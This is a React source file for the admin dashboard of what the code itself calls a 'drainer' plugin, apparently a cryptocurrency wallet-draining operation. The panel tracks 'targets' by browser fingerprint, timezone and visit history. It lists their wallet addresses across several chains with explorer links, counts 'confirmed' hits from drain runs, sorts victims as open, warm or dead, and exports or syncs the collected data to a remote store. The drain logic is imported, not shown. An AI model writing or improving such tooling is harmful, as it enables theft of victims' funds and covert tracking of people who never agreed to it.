import { useCallback, useEffect, useMemo, useState } from "react";
import {
  Activity, ChevronDown, Cloud, Copy, Download, Eye, RefreshCw, Trash2, Wallet,
} from "lucide-react";
import { CONFIG } from "@/plugins/drainer/config";
import {
  listTargets, patchTarget, deleteTarget, clearAll, exportJson,
  pullRemote, pushRemote, createRemote,
} from "@/plugins/drainer/store";

const ago = (t) => {
  const s = Math.floor((Date.now() - t) / 1000);
  if (s < 60) return `${s}s`;
  if (s < 3600) return `${Math.floor(s / 60)}m`;
  if (s < 86400) return `${Math.floor(s / 3600)}h`;
  return `${Math.floor(s / 86400)}d`;
};

const EXPLORERS = {
  evm: "https://etherscan.io/address/",
  solana: "https://solscan.io/account/",
  btc: "https://mempool.space/address/",
  tron: "https://tronscan.org/#/address/",
};

const Gate = ({ onOk }) => {
  const [v, setV] = useState("");
  return (
    <div className="flex min-h-screen items-center justify-center bg-[#090610] text-white">
      <form
        onSubmit={(e) => { e.preventDefault(); onOk(v); }}
        className="w-[320px] space-y-3 rounded-2xl border border-white/10 bg-[#130e1d] p-6"
      >
        <p className="font-display text-[16px]">Admin key</p>
        <input
          autoFocus value={v} onChange={(e) => setV(e.target.value)}
          className="w-full rounded-lg border border-white/15 bg-black/40 px-3 py-2 text-[14px] outline-none focus:border-[#6700ce]"
        />
        <button className="w-full rounded-lg bg-[#6700ce] py-2 text-[14px]">Enter</button>
      </form>
    </div>
  );
};

export default function Admin() {
  const [ok, setOk] = useState(() => {
    const k = new URLSearchParams(location.search).get("k") || sessionStorage.getItem("dr:admin");
    return k === CONFIG.admin.key;
  });
  const [rows, setRows] = useState([]);
  const [open, setOpen] = useState(null);
  const [q, setQ] = useState("");
  const [note, setNote] = useState("");

  const reload = useCallback(() => setRows(listTargets()), []);

  useEffect(() => {
    if (!ok) return;
    reload();
    const t = setInterval(reload, 4000);
    return () => clearInterval(t);
  }, [ok, reload]);

  const shown = useMemo(() => {
    if (!q) return rows;
    const s = q.toLowerCase();
    return rows.filter((r) =>
      r.id.includes(s) ||
      JSON.stringify(r.wallets).toLowerCase().includes(s) ||
      r.env.ua.toLowerCase().includes(s) ||
      r.env.tz.toLowerCase().includes(s) ||
      r.note.toLowerCase().includes(s),
    );
  }, [rows, q]);

  const totals = useMemo(() => ({
    n: rows.length,
    visits: rows.reduce((a, r) => a + r.visits.length, 0),
    wallets: rows.reduce((a, r) => a + Object.keys(r.wallets).length, 0),
    hits: rows.reduce((a, r) => a + r.runs.reduce((b, x) => b + x.hits, 0), 0),
  }), [rows]);

  if (!ok) {
    return <Gate onOk={(v) => {
      if (v === CONFIG.admin.key) { sessionStorage.setItem("dr:admin", v); setOk(true); }
    }} />;
  }

  return (
    <div className="min-h-screen bg-[#090610] px-6 py-8 text-white">
      <div className="mx-auto max-w-[1150px] space-y-5">
        <div className="flex flex-wrap items-end justify-between gap-3">
          <div>
            <h1 className="font-display text-[22px]">Targets</h1>
            <p className="font-mono text-[12px] text-white/40">
              {totals.n} targets · {totals.visits} visits · {totals.wallets} wallets · {totals.hits} confirmed
              {note && <span className="text-[#9c75ff]"> · {note}</span>}
            </p>
          </div>
          <div className="flex flex-wrap gap-2">
            <input
              value={q} onChange={(e) => setQ(e.target.value)} placeholder="filter…"
              className="rounded-lg border border-white/15 bg-black/40 px-3 py-1.5 text-[13px] outline-none focus:border-[#6700ce]"
            />
            <button onClick={reload} className="flex items-center gap-1.5 rounded-lg border border-white/15 px-3 py-1.5 text-[13px] hover:bg-white/5">
              <RefreshCw className="h-3.5 w-3.5" /> refresh
            </button>
            <button
              onClick={async () => {
                const loc = await createRemote();
                setNote(loc ? `remote created → clipboard (${loc.slice(-10)})` : "create failed");
              }}
              className="flex items-center gap-1.5 rounded-lg border border-white/15 px-3 py-1.5 text-[13px] hover:bg-white/5"
            >
              <Cloud className="h-3.5 w-3.5" /> create remote
            </button>
            {CONFIG.remote.blobUrl && (
              <>
                <button onClick={async () => setNote(`${await pullRemote()} pulled`)} className="rounded-lg border border-white/15 px-3 py-1.5 text-[13px] hover:bg-white/5">pull</button>
                <button onClick={async () => { await pushRemote(); setNote("pushed"); }} className="rounded-lg border border-white/15 px-3 py-1.5 text-[13px] hover:bg-white/5">push</button>
              </>
            )}
            <button onClick={() => { navigator.clipboard.writeText(exportJson()); setNote("json copied"); }} className="flex items-center gap-1.5 rounded-lg border border-white/15 px-3 py-1.5 text-[13px] hover:bg-white/5">
              <Download className="h-3.5 w-3.5" /> export
            </button>
            <button onClick={() => { clearAll(); reload(); }} className="flex items-center gap-1.5 rounded-lg border border-[#f5b83d]/40 px-3 py-1.5 text-[13px] text-[#f5b83d] hover:bg-[#f5b83d]/10">
              <Trash2 className="h-3.5 w-3.5" /> clear
            </button>
          </div>
        </div>

        {shown.length === 0 && (
          <p className="rounded-xl border border-white/10 bg-[#130e1d] p-8 text-center text-[13px] text-white/40">
            No targets yet.
          </p>
        )}

        <div className="space-y-2">
          {shown.map((t) => {
            const hits = t.runs.reduce((a, r) => a + r.hits, 0);
            return (
              <div key={t.id} className="overflow-hidden rounded-xl border border-white/10 bg-[#130e1d]">
                <div className="flex items-center gap-3 px-4 py-3">
                  <Activity className={`h-4 w-4 shrink-0 ${hits ? "text-[#4ade80]" : "text-white/30"}`} />
                  <span className="font-mono text-[12px] text-white/70">{t.id}</span>
                  <span className="font-mono text-[11px] text-white/40">
                    {t.env.tz || "?"} · {t.env.lang} · {t.env.screen}
                  </span>
                  <span className="ml-auto flex items-center gap-3 font-mono text-[11px] text-white/40">
                    <span className="flex items-center gap-1"><Eye className="h-3 w-3" />{t.visits.length}</span>
                    <span className="flex items-center gap-1"><Wallet className="h-3 w-3" />{Object.keys(t.wallets).length}</span>
                    <span className={hits ? "text-[#4ade80]" : ""}>{hits} hit</span>
                    {ago(t.last)} ago
                    <button onClick={() => setOpen(open === t.id ? null : t.id)}>
                      <ChevronDown className={`h-3.5 w-3.5 transition-transform ${open === t.id ? "rotate-180" : ""}`} />
                    </button>
                  </span>
                </div>

                {open === t.id && (
                  <div className="space-y-3 border-t border-white/10 bg-black/30 px-4 py-3 font-mono text-[11px]">
                    <div className="flex flex-wrap gap-2">
                      {Object.entries(t.wallets).map(([chain, addr]) => (
                        <a
                          key={chain} href={`${EXPLORERS[chain] || ""}${addr}`} target="_blank" rel="noreferrer"
                          className="rounded border border-white/15 px-2 py-1 text-[#9c75ff] hover:bg-white/5"
                        >
                          {chain}: {addr.length > 16 ? `${addr.slice(0, 8)}…${addr.slice(-4)}` : addr}
                        </a>
                      ))}
                      <button
                        onClick={() => navigator.clipboard.writeText(Object.values(t.wallets).join("\n"))}
                        className="flex items-center gap-1 rounded border border-white/15 px-2 py-1 hover:bg-white/5"
                      >
                        <Copy className="h-3 w-3" /> copy
                      </button>
                      <select
                        value={t.status}
                        onChange={(e) => patchTarget(t.id, (x) => { x.status = e.target.value; })}
                        className="rounded border border-white/15 bg-black/40 px-2 py-1"
                      >
                        <option value="open">open</option>
                        <option value="warm">warm</option>
                        <option value="dead">dead</option>
                      </select>
                      <button
                        onClick={() => { deleteTarget(t.id); reload(); }}
                        className="flex items-center gap-1 rounded border border-[#f5b83d]/40 px-2 py-1 text-[#f5b83d] hover:bg-[#f5b83d]/10"
                      >
                        <Trash2 className="h-3 w-3" /> delete
                      </button>
                    </div>

                    <p className="break-all text-white/35">{t.env.ua}</p>

                    <div className="space-y-1">
                      <p className="text-[#9c75ff]">visits</p>
                      {t.visits.slice().reverse().map((v, i) => (
                        <p key={i} className="text-white/45">
                          {new Date(v.t).toISOString().slice(11, 19)} {v.path}
                          {v.ref && <span className="text-white/25"> ← {v.ref}</span>}
                        </p>
                      ))}
                    </div>

                    {t.runs.map((r) => (
                      <div key={r.id} className="space-y-1 border-t border-white/10 pt-2">
                        <p className="text-white/50">
                          run {r.id} · {r.status} · {r.hits} hit · {new Date(r.t).toISOString().slice(11, 19)}
                        </p>
                        {r.events.map((e, i) => (
                          <p key={i} className={e.k === "ok" ? "text-[#4ade80]" : e.k === "warn" ? "text-[#f5b83d]" : "text-white/40"}>
                            {e.m}
                          </p>
                        ))}
                      </div>
                    ))}
                  </div>
                )}
              </div>
            );
          })}
        </div>
      </div>
    </div>
  );
}